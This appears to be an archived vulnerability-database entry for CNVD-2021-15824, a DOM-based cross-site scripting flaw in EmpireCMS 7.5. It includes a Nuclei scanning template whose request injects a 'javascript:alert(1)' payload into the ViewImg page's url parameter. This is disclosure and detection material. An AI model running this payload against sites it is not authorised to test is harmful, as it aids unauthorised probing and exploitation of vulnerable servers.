---
title: 'CNVD-2021-15824: EmpireCMS 7.5 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EmpireCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-15824.yaml
biupoc_url: https://poc.biu.life/ti/4uLO8HVPmEuW-mAt9DgDZB-Uk-DGPBtmdnydEkg5MLAxAtk11IeN6F6kFBtvtkOvxYgX_huiZF9V-tZ8Hpz5KG_Jf_95PSy_99hqRpM
references:
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-15824.yaml
- https://s4e.io/tools/empirecms-cross-site-scripting-cnvd-2021-15824
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-15824.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-896716
- https://zhuanlan.zhihu.com/p/363533931
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/EmpireCMS/EmpireCMS%20V7.5%E5%90%8E%E5%8F%B0xss%E6%BC%8F%E6%B4%9E/
- https://zone.ci/e/tags/index.php?page=20&tagname=xss%E6%BC%8F%E6%B4%9E&line=25&tempid=11
- https://www.bilibili.com/read/cv10441910
---

# CNVD-2021-15824: EmpireCMS 7.5 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4uLO8HVPmEuW-mAt9DgDZB-Uk-DGPBtmdnydEkg5MLAxAtk11IeN6F6kFBtvtkOvxYgX_huiZF9V-tZ8Hpz5KG_Jf_95PSy_99hqRpM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EmpireCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EmpireCMS is vulnerable to a DOM based cross-site scripting attack.

## PoC

```yaml
id: CNVD-2021-15824

info:
  name: EmpireCMS 7.5 - Cross-Site Scripting
  author: daffainfo,pikpikcu
  severity: high
  description: EmpireCMS is vulnerable to a DOM based cross-site scripting attack.
  reference:
    - https://sourceforge.net/projects/empirecms/
    - https://www.bilibili.com/read/cv10441910
    - https://vul.wangan.com/a/CNVD-2021-15824
    - https://github.com/leadscloud/EmpireCMS/issues/4
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: cnvd2021,cnvd,empirecms,xss,domxss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/e/ViewImg/index.html?url=javascript:alert(1)"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'if(Request("url")!=0)'
          - 'href=\""+Request("url")+"\"'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008fc28d43515f5f233e7264619ecbf911f7c7861ea29c4a9854c3b88d9a864cd102200f8d386550101090bf31178d475bed0249459fd69e47826d45f84ed19e494789:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-15824-empirecms-7-5-cross-site-scripting.yaml`](../../pocs/2025/2025_cnvd-2021-15824-empirecms-7-5-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-15824.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-15824.yaml
- https://s4e.io/tools/empirecms-cross-site-scripting-cnvd-2021-15824
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-15824.yaml
- https://avd.aliyun.com/detail?id=AVD-2021-896716
- https://zhuanlan.zhihu.com/p/363533931
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/EmpireCMS/EmpireCMS%20V7.5%E5%90%8E%E5%8F%B0xss%E6%BC%8F%E6%B4%9E/
- https://zone.ci/e/tags/index.php?page=20&tagname=xss%E6%BC%8F%E6%B4%9E&line=25&tempid=11
- https://www.bilibili.com/read/cv10441910
